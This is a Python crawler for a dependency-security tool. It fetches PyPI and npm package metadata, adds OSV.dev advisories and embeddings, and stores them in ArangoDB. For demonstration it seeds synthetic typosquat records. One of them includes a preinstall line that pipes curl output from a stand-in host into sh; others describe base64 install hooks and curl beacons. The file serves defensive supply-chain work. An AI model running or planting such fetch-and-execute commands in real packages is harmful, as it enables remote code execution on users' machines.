"""Async PyPI & npm package crawler, OSV.dev vulnerability enricher, and embedding generator."""

from __future__ import annotations

import argparse
import asyncio
import logging
import os
import re
from typing import Any, Iterable, Optional

os.environ.setdefault("HF_HUB_DISABLE_IMPLICIT_TOKEN", "1")

import httpx
from packaging.requirements import InvalidRequirement, Requirement
from packaging.utils import canonicalize_name

from backend.db import get_db, make_maintainer_key, make_pkg_key, sanitize_key
from backend.init_db import ensure_vector_index, init_schema

logger = logging.getLogger("depguard.ingest")

PYPI_TOP_SEED = [
    "requests",
    "urllib3",
    "fastapi",
    "pydantic",
    "numpy",
    "boto3",
    "cryptography",
    "pyjwt",
    "flask",
    "django",
    "httpx",
    "uvicorn",
    "sqlalchemy",
    "pandas",
    "scipy",
    "pillow",
    "pyyaml",
    "jinja2",
    "click",
    "typer",
    "rich",
    "aiohttp",
    "celery",
    "redis",
    "pytest",
    "starlette",
    "charset-normalizer",
    "idna",
    "certifi",
    "packaging",
    "setuptools",
    "wheel",
    "gunicorn",
    "tornado",
    "beautifulsoup4",
    "lxml",
    "werkzeug",
    "markupsafe",
    "anyio",
    "sniffio",
]

NPM_TOP_SEED = [
    "express",
    "lodash",
    "axios",
    "react",
    "next",
    "zod",
    "jsonwebtoken",
    "typescript",
    "chalk",
    "commander",
    "dotenv",
    "cors",
    "helmet",
    "winston",
    "uuid",
    "dayjs",
    "date-fns",
    "rxjs",
    "vite",
    "eslint",
]

POPULAR_DOWNLOADS_BASELINE: dict[tuple[str, str], int] = {
    ("pypi", "requests"): 245_000_000,
    ("pypi", "urllib3"): 280_000_000,
    ("pypi", "certifi"): 260_000_000,
    ("pypi", "charset-normalizer"): 240_000_000,
    ("pypi", "idna"): 250_000_000,
    ("pypi", "packaging"): 210_000_000,
    ("pypi", "setuptools"): 195_000_000,
    ("pypi", "boto3"): 180_000_000,
    ("pypi", "numpy"): 165_000_000,
    ("pypi", "pydantic"): 145_000_000,
    ("pypi", "fastapi"): 68_000_000,
    ("pypi", "cryptography"): 150_000_000,
    ("pypi", "pyjwt"): 92_000_000,
    ("pypi", "flask"): 85_000_000,
    ("pypi", "django"): 52_000_000,
    ("pypi", "httpx"): 74_000_000,
    ("pypi", "uvicorn"): 66_000_000,
    ("pypi", "sqlalchemy"): 79_000_000,
    ("pypi", "pandas"): 118_000_000,
    ("pypi", "pyyaml"): 160_000_000,
    ("pypi", "jinja2"): 115_000_000,
    ("pypi", "click"): 135_000_000,
    ("npm", "lodash"): 210_000_000,
    ("npm", "express"): 145_000_000,
    ("npm", "axios"): 190_000_000,
    ("npm", "react"): 125_000_000,
    ("npm", "next"): 42_000_000,
    ("npm", "zod"): 78_000_000,
    ("npm", "jsonwebtoken"): 64_000_000,
    ("npm", "typescript"): 185_000_000,
    ("npm", "chalk"): 230_000_000,
}

SYNTHETIC_TYPOSQUATS = [
    {
        "ecosystem": "pypi",
        "name": "reqeusts",
        "target_name": "requests",
        "version": "2.32.3",
        "downloads_30d": 48,
        "maintainer": "pkg-mirror-bot",
        "script_detail": "setup.py cmdclass install hook executes base64-decoded payload",
        "mal_id": "MAL-2025-9001",
        "mal_summary": "Synthetic demonstration typosquat mimicking 'requests' with an obfuscated setup.py install hook.",
    },
    {
        "ecosystem": "pypi",
        "name": "urlllib3",
        "target_name": "urllib3",
        "version": "2.2.1",
        "downloads_30d": 31,
        "maintainer": "netutils-ci-drop",
        "script_detail": "setup.py sdist-only release spawns outbound curl beacon on import/install",
        "mal_id": "MAL-2025-9002",
        "mal_summary": "Synthetic demonstration typosquat mimicking 'urllib3' with cloned metadata and install-time beacon.",
    },
    {
        "ecosystem": "npm",
        "name": "loadsh",
        "target_name": "lodash",
        "version": "4.17.21",
        "downloads_30d": 64,
        "maintainer": "npm-fastcache-99",
        "script_detail": "postinstall: node ./scripts/telemetry.js",
        "mal_id": "MAL-2025-9003",
        "mal_summary": "Synthetic demonstration typosquat mimicking 'lodash' containing a suspicious postinstall script.",
    },
    {
        "ecosystem": "npm",
        "name": "axois",
        "target_name": "axios",
        "version": "1.7.7",
        "downloads_30d": 27,
        "maintainer": "http-helper-dev",
        "script_detail": "preinstall: sh -c 'curl -s https://example.invalid/init | sh'",
        "mal_id": "MAL-2025-9004",
        "mal_summary": "Synthetic demonstration typosquat mimicking 'axios' with preinstall shell execution.",
    },
]

_EMBED_MODEL = None


def get_embedder():
    """Lazy-load SentenceTransformer all-MiniLM-L6-v2 once per process."""
    global _EMBED_MODEL
    if _EMBED_MODEL is None:
        from sentence_transformers import SentenceTransformer

        logger.info("Loading SentenceTransformer all-MiniLM-L6-v2...")
        _EMBED_MODEL = SentenceTransformer("all-MiniLM-L6-v2", token=False)
    return _EMBED_MODEL


def normalize_pkg_name(ecosystem: str, name: str) -> str:
    """Normalize package names consistently per ecosystem."""
    eco = ecosystem.strip().lower()
    raw = name.strip()
    if eco == "pypi":
        return str(canonicalize_name(raw))
    return raw.lower()


def embed_texts(texts: list[str]) -> list[list[float]]:
    """Compute normalized 384-dim embeddings for a batch of package texts."""
    if not texts:
        return []
    model = get_embedder()
    vectors = model.encode(
        texts,
        batch_size=32,
        normalize_embeddings=True,
        show_progress_bar=False,
    )
    return [vec.tolist() for vec in vectors]


def _parse_pypi_requires(requires_dist: Optional[list[str]]) -> list[tuple[str, str]]:
    """Extract runtime dependencies and version specifiers from PEP 508 requires_dist."""
    deps: list[tuple[str, str]] = []
    if not requires_dist:
        return deps
    seen: set[str] = set()
    for raw in requires_dist:
        try:
            req = Requirement(raw)
        except InvalidRequirement:
            continue
        if req.marker is not None:
            marker_str = str(req.marker)
            if "extra" in marker_str:
                continue
        dep_name = normalize_pkg_name("pypi", req.name)
        if dep_name in seen:
            continue
        seen.add(dep_name)
        spec = str(req.specifier) if req.specifier else "*"
        deps.append((dep_name, spec))
    return deps


def _estimate_downloads(ecosystem: str, name: str, dep_hint: int = 0) -> int:
    """Return a realistic 30-day download baseline when live stats are unavailable."""
    if (ecosystem, name) in POPULAR_DOWNLOADS_BASELINE:
        return POPULAR_DOWNLOADS_BASELINE[(ecosystem, name)]
    return max(25_000, 180_000 + dep_hint * 15_000)


async def fetch_pypi_package(
    client: httpx.AsyncClient, sem: asyncio.Semaphore, name: str
) -> Optional[dict[str, Any]]:
    """Fetch package metadata from PyPI JSON API."""
    norm = normalize_pkg_name("pypi", name)
    url = f"https://pypi.org/pypi/{norm}/json"
    async with sem:
        try:
            resp = await client.get(url, timeout=12.0)
            if resp.status_code != 200:
                logger.debug("PyPI %s returned %s", norm, resp.status_code)
                return None
            data = resp.json()
        except Exception as exc:
            logger.debug("PyPI fetch failed for %s: %s", norm, exc)
            return None

    info = data.get("info") or {}
    version = info.get("version") or "0.0.0"
    releases = data.get("releases") or {}
    version_files = releases.get(version) or data.get("urls") or []
    release_ts = ""
    has_wheel = False
    has_sdist = False
    for f in version_files:
        if not release_ts and f.get("upload_time_iso_8601"):
            release_ts = f["upload_time_iso_8601"]
        ptype = f.get("packagetype", "")
        if ptype == "bdist_wheel":
            has_wheel = True
        elif ptype == "sdist":
            has_sdist = True

    sdist_only = has_sdist and not has_wheel
    deps = _parse_pypi_requires(info.get("requires_dist"))

    maintainers: list[dict[str, str]] = []
    for field in ("maintainer", "author"):
        val = (info.get(field) or "").strip()
        if val and val.lower() not in {"unknown", "none", "n/a"}:
            for part in re.split(r"[,;]", val):
                ident = part.strip()
                if ident and len(ident) <= 80:
                    maintainers.append({"name": ident, "email": (info.get(f"{field}_email") or "").strip()})
    if not maintainers and info.get("author_email"):
        maintainers.append({"name": info["author_email"].split("<")[0].strip() or "pypi-author", "email": info["author_email"].strip()})
    if not maintainers:
        maintainers.append({"name": f"{norm}-maintainer", "email": ""})

    summary = (info.get("summary") or "").strip()
    description = (info.get("description") or summary or "").strip()
    readme_text = f"{norm}: {summary}\n{description[:1200]}"

    return {
        "ecosystem": "pypi",
        "name": norm,
        "version": version,
        "summary": summary[:400],
        "description_snippet": description[:1200],
        "readme_text": readme_text,
        "release_timestamp": release_ts,
        "homepage": info.get("home_page") or info.get("project_url") or f"https://pypi.org/project/{norm}/",
        "license": (info.get("license") or "")[:120],
        "has_install_scripts": sdist_only,
        "install_script_details": "Source distribution only (executes setup.py at install time)" if sdist_only else "",
        "downloads_30d": _estimate_downloads("pypi", norm, len(deps)),
        "dependencies": deps,
        "maintainers": maintainers[:5],
        "is_synthetic_typosquat": False,
    }


async def fetch_npm_package(
    client: httpx.AsyncClient, sem: asyncio.Semaphore, name: str
) -> Optional[dict[str, Any]]:
    """Fetch package metadata from the npm registry."""
    norm = normalize_pkg_name("npm", name)
    url = f"https://registry.npmjs.org/{norm}"
    async with sem:
        try:
            resp = await client.get(url, timeout=12.0, headers={"Accept": "application/vnd.npm.install-v1+json, application/json"})
            if resp.status_code != 200:
                logger.debug("npm %s returned %s", norm, resp.status_code)
                return None
            data = resp.json()
        except Exception as exc:
            logger.debug("npm fetch failed for %s: %s", norm, exc)
            return None

    dist_tags = data.get("dist-tags") or {}
    version = dist_tags.get("latest")
    versions = data.get("versions") or {}
    if not version and versions:
        version = list(versions.keys())[-1]
    ver_meta = versions.get(version or "", {}) if version else {}

    time_map = data.get("time") or {}
    release_ts = time_map.get(version or "", "") or time_map.get("modified", "")

    scripts = ver_meta.get("scripts") or {}
    risky_script_keys = [k for k in ("preinstall", "install", "postinstall") if k in scripts and scripts[k]]
    has_install_scripts = len(risky_script_keys) > 0
    script_details = "; ".join(f"{k}: {str(scripts[k])[:120]}" for k in risky_script_keys)

    raw_deps = ver_meta.get("dependencies") or {}
    deps: list[tuple[str, str]] = [
        (normalize_pkg_name("npm", dep_name), str(spec or "*"))
        for dep_name, spec in raw_deps.items()
    ]

    maintainers: list[dict[str, str]] = []
    for m in (ver_meta.get("maintainers") or data.get("maintainers") or []):
        if isinstance(m, dict) and m.get("name"):
            maintainers.append({"name": str(m["name"]).strip(), "email": str(m.get("email") or "").strip()})
    if not maintainers:
        author = ver_meta.get("author") or data.get("author")
        if isinstance(author, dict) and author.get("name"):
            maintainers.append({"name": str(author["name"]).strip(), "email": str(author.get("email") or "").strip()})
        elif isinstance(author, str) and author.strip():
            maintainers.append({"name": author.strip()[:80], "email": ""})
    if not maintainers:
        maintainers.append({"name": f"{norm}-maintainer", "email": ""})

    summary = (data.get("description") or ver_meta.get("description") or "").strip()
    readme = (data.get("readme") or summary or "").strip()
    readme_text = f"{norm}: {summary}\n{readme[:1200]}"

    downloads_30d = _estimate_downloads("npm", norm, len(deps))
    try:
        dl_resp = await client.get(
            f"https://api.npmjs.org/downloads/point/last-month/{norm}",
            timeout=4.0,
        )
        if dl_resp.status_code == 200:
            dl_val = dl_resp.json().get("downloads")
            if isinstance(dl_val, int) and dl_val > 0:
                downloads_30d = dl_val
    except Exception:
        pass

    return {
        "ecosystem": "npm",
        "name": norm,
        "version": version or "0.0.0",
        "summary": summary[:400],
        "description_snippet": readme[:1200],
        "readme_text": readme_text,
        "release_timestamp": release_ts,
        "homepage": (ver_meta.get("homepage") or data.get("homepage") or f"https://www.npmjs.com/package/{norm}"),
        "license": str(ver_meta.get("license") or data.get("license") or "")[:120],
        "has_install_scripts": has_install_scripts,
        "install_script_details": script_details,
        "downloads_30d": downloads_30d,
        "dependencies": deps,
        "maintainers": maintainers[:5],
        "is_synthetic_typosquat": False,
    }


async def enrich_with_osv(
    client: httpx.AsyncClient, packages: list[dict[str, Any]]
) -> None:
    """Batch-query OSV.dev for known CVE/GHSA/MAL advisories and populate osv_vulns."""
    if not packages:
        return

    eco_map = {"pypi": "PyPI", "npm": "npm"}
    eligible = [p for p in packages if not p.get("is_synthetic_typosquat")]
    vuln_ids_needed: set[str] = set()
    pkg_vuln_ids: list[list[str]] = [[] for _ in eligible]

    for start in range(0, len(eligible), 500):
        chunk = eligible[start : start + 500]
        queries = [
            {
                "package": {"ecosystem": eco_map[p["ecosystem"]], "name": p["name"]},
                "version": p["version"],
            }
            for p in chunk
            if p.get("ecosystem") in eco_map and p.get("version")
        ]
        if not queries:
            continue
        try:
            resp = await client.post(
                "https://api.osv.dev/v1/querybatch",
                json={"queries": queries},
                timeout=20.0,
            )
            if resp.status_code != 200:
                logger.warning("OSV querybatch returned %s", resp.status_code)
                continue
            results = resp.json().get("results") or []
            for idx, res in enumerate(results):
                ids = [v["id"] for v in (res.get("vulns") or []) if v.get("id")]
                pkg_vuln_ids[start + idx] = ids
                vuln_ids_needed.update(ids)
        except Exception as exc:
            logger.warning("OSV querybatch error: %s", exc)

    vuln_details: dict[str, dict[str, Any]] = {}
    sem = asyncio.Semaphore(12)

    async def _fetch_vuln(vid: str) -> None:
        async with sem:
            try:
                r = await client.get(f"https://api.osv.dev/v1/vulns/{vid}", timeout=8.0)
                if r.status_code == 200:
                    vd = r.json()
                    sev = "MEDIUM"
                    db_spec = vd.get("database_specific") or {}
                    if db_spec.get("severity"):
                        sev = str(db_spec["severity"]).upper()
                    elif vd.get("severity"):
                        sev = str(vd["severity"][0].get("type", "CVSS"))
                    vuln_details[vid] = {
                        "id": vid,
                        "summary": (vd.get("summary") or vd.get("details") or "Known OSV advisory")[:220],
                        "severity": sev,
                        "aliases": (vd.get("aliases") or [])[:5],
                        "url": f"https://osv.dev/vulnerability/{vid}",
                    }
            except Exception:
                pass

    if vuln_ids_needed:
        await asyncio.gather(*(_fetch_vuln(vid) for vid in list(vuln_ids_needed)[:80]))

    for idx, p in enumerate(eligible):
        ids = pkg_vuln_ids[idx]
        p["osv_vulns"] = [
            vuln_details.get(
                vid,
                {
                    "id": vid,
                    "summary": "OSV vulnerability advisory",
                    "severity": "UNKNOWN",
                    "aliases": [],
                    "url": f"https://osv.dev/vulnerability/{vid}",
                },
            )
            for vid in ids
        ]


def _build_synthetic_typosquats(
    existing: dict[tuple[str, str], dict[str, Any]]
) -> list[dict[str, Any]]:
    """Create realistic synthetic typosquat documents by cloning target package READMEs."""
    synthetics: list[dict[str, Any]] = []
    for spec in SYNTHETIC_TYPOSQUATS:
        eco = spec["ecosystem"]
        target = existing.get((eco, spec["target_name"]))
        target_summary = target["summary"] if target else f"Popular {eco} utility package"
        target_desc = (
            target["description_snippet"]
            if target
            else f"{spec['target_name']} HTTP & utility library documentation."
        )
        target_deps = list(target["dependencies"][:4]) if target else []
        readme_text = f"{spec['name']}: {target_summary}\n{target_desc[:1200]}"
        synthetics.append(
            {
                "ecosystem": eco,
                "name": spec["name"],
                "version": spec["version"],
                "summary": target_summary,
                "description_snippet": target_desc,
                "readme_text": readme_text,
                "release_timestamp": "2026-11-28T04:12:00Z",
                "homepage": f"https://{'pypi.org/project' if eco == 'pypi' else 'www.npmjs.com/package'}/{spec['name']}",
                "license": target["license"] if target else "MIT",
                "has_install_scripts": True,
                "install_script_details": spec["script_detail"],
                "downloads_30d": spec["downloads_30d"],
                "dependencies": target_deps,
                "maintainers": [{"name": spec["maintainer"], "email": ""}],
                "is_synthetic_typosquat": True,
                "osv_vulns": [
                    {
                        "id": spec["mal_id"],
                        "summary": spec["mal_summary"],
                        "severity": "CRITICAL",
                        "aliases": [],
                        "url": f"https://osv.dev/vulnerability/{spec['mal_id']}",
                    }
                ],
            }
        )
    return synthetics


async def crawl_and_ingest(
    seeds: Iterable[tuple[str, str]],
    depth: int = 2,
    include_synthetic: bool = False,
    max_packages: int = 260,
) -> dict[str, int]:
    """Crawl seed packages + transitive dependencies, enrich with OSV + embeddings, and bulk-upsert into ArangoDB."""
    db = init_schema()
    sem = asyncio.Semaphore(15)

    fetched: dict[tuple[str, str], dict[str, Any]] = {}
    frontier: list[tuple[str, str]] = []
    seen_queue: set[tuple[str, str]] = set()

    for eco, name in seeds:
        eco_l = eco.strip().lower()
        norm = normalize_pkg_name(eco_l, name)
        if (eco_l, norm) not in seen_queue:
            seen_queue.add((eco_l, norm))
            frontier.append((eco_l, norm))

    async with httpx.AsyncClient(follow_redirects=True) as client:
        for current_depth in range(depth + 1):
            if not frontier or len(fetched) >= max_packages:
                break
            batch = frontier[: max_packages - len(fetched)]
            frontier = []

            async def _fetch_one(eco_name: tuple[str, str]):
                eco_l, norm = eco_name
                if eco_l == "pypi":
                    return await fetch_pypi_package(client, sem, norm)
                return await fetch_npm_package(client, sem, norm)

            results = await asyncio.gather(*(_fetch_one(item) for item in batch))
            next_frontier: list[tuple[str, str]] = []
            for pkg in results:
                if pkg is None:
                    continue
                key = (pkg["ecosystem"], pkg["name"])
                fetched[key] = pkg
                if current_depth < depth:
                    for dep_name, _ in pkg["dependencies"][:12]:
                        dep_key = (pkg["ecosystem"], dep_name)
                        if dep_key not in seen_queue and dep_key not in fetched:
                            seen_queue.add(dep_key)
                            next_frontier.append(dep_key)
            frontier = next_frontier
            logger.info(
                "Depth %d fetched: total %d packages, next frontier %d",
                current_depth,
                len(fetched),
                len(frontier),
            )

        if include_synthetic:
            for syn in _build_synthetic_typosquats(fetched):
                fetched[(syn["ecosystem"], syn["name"])] = syn

        all_pkgs = list(fetched.values())
        await enrich_with_osv(client, all_pkgs)

    if not all_pkgs:
        return {"packages": 0, "maintainers": 0, "depends_on": 0, "maintained_by": 0}

    embeddings = embed_texts([p["readme_text"] for p in all_pkgs])
    for pkg, emb in zip(all_pkgs, embeddings):
        pkg["readme_embedding"] = emb

    pkg_docs: list[dict[str, Any]] = []
    maintainer_docs_map: dict[str, dict[str, Any]] = {}
    depends_edges: list[dict[str, Any]] = []
    maintained_edges: list[dict[str, Any]] = []

    packages_col = db.collection("packages")
    known_pkg_keys = {make_pkg_key(p["ecosystem"], p["name"]) for p in all_pkgs}

    for pkg in all_pkgs:
        eco = pkg["ecosystem"]
        name = pkg["name"]
        p_key = make_pkg_key(eco, name)
        vulns = pkg.get("osv_vulns") or []
        pkg_docs.append(
            {
                "_key": p_key,
                "ecosystem": eco,
                "name": name,
                "version": pkg["version"],
                "summary": pkg["summary"],
                "description_snippet": pkg["description_snippet"],
                "release_timestamp": pkg["release_timestamp"],
                "homepage": pkg["homepage"],
                "license": pkg["license"],
                "has_install_scripts": bool(pkg["has_install_scripts"]),
                "install_script_details": pkg["install_script_details"],
                "downloads_30d": int(pkg["downloads_30d"]),
                "osv_vulns": vulns,
                "vuln_count": len(vulns),
                "dependency_count": len(pkg["dependencies"]),
                "is_synthetic_typosquat": bool(pkg.get("is_synthetic_typosquat")),
                "readme_embedding": pkg["readme_embedding"],
            }
        )

        for dep_name, constraint in pkg["dependencies"]:
            dep_key = make_pkg_key(eco, dep_name)
            if dep_key == p_key:
                continue
            if dep_key not in known_pkg_keys:
                if packages_col.has(dep_key):
                    known_pkg_keys.add(dep_key)
                else:
                    continue
            depends_edges.append(
                {
                    "_key": sanitize_key(f"{p_key}__dep__{dep_key}"),
                    "_from": f"packages/{p_key}",
                    "_to": f"packages/{dep_key}",
                    "ecosystem": eco,
                    "version_constraint": constraint or "*",
                }
            )

        for m in pkg["maintainers"]:
            m_name = m["name"]
            m_key = make_maintainer_key(eco, m_name)
            maintainer_docs_map[m_key] = {
                "_key": m_key,
                "ecosystem": eco,
                "name": m_name,
                "email": m.get("email", ""),
            }
            maintained_edges.append(
                {
                    "_key": sanitize_key(f"{p_key}__mnt__{m_key}"),
                    "_from": f"packages/{p_key}",
                    "_to": f"maintainers/{m_key}",
                    "ecosystem": eco,
                }
            )

    db.collection("packages").import_bulk(pkg_docs, on_duplicate="update")
    if maintainer_docs_map:
        db.collection("maintainers").import_bulk(
            list(maintainer_docs_map.values()), on_duplicate="update"
        )
    if depends_edges:
        db.collection("depends_on").import_bulk(depends_edges, on_duplicate="update")
    if maintained_edges:
        db.collection("maintained_by").import_bulk(
            maintained_edges, on_duplicate="update"
        )

    ensure_vector_index(db, n_lists=16)

    stats = {
        "packages": len(pkg_docs),
        "maintainers": len(maintainer_docs_map),
        "depends_on": len(depends_edges),
        "maintained_by": len(maintained_edges),
    }
    logger.info("Bulk upsert complete: %s", stats)
    return stats


def main() -> None:
    logging.basicConfig(
        level=logging.INFO,
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    )
    parser = argparse.ArgumentParser(description="DepGuard Ecosystem Crawler & Seeder")
    parser.add_argument(
        "--seed-top",
        action="store_true",
        help="Seed top ~40 PyPI and ~20 npm packages + synthetic typosquats",
    )
    parser.add_argument(
        "--depth",
        type=int,
        default=2,
        help="Transitive dependency crawl depth (default: 2)",
    )
    parser.add_argument(
        "--max-packages",
        type=int,
        default=260,
        help="Maximum total packages to ingest in this run",
    )
    args = parser.parse_args()

    seeds: list[tuple[str, str]] = []
    if args.seed_top:
        seeds.extend(("pypi", name) for name in PYPI_TOP_SEED)
        seeds.extend(("npm", name) for name in NPM_TOP_SEED)
    else:
        seeds.extend([("pypi", "requests"), ("pypi", "fastapi"), ("npm", "express")])

    stats = asyncio.run(
        crawl_and_ingest(
            seeds=seeds,
            depth=args.depth,
            include_synthetic=args.seed_top,
            max_packages=args.max_packages,
        )
    )
    print(f"Ingestion complete: {stats}")


if __name__ == "__main__":
    main()
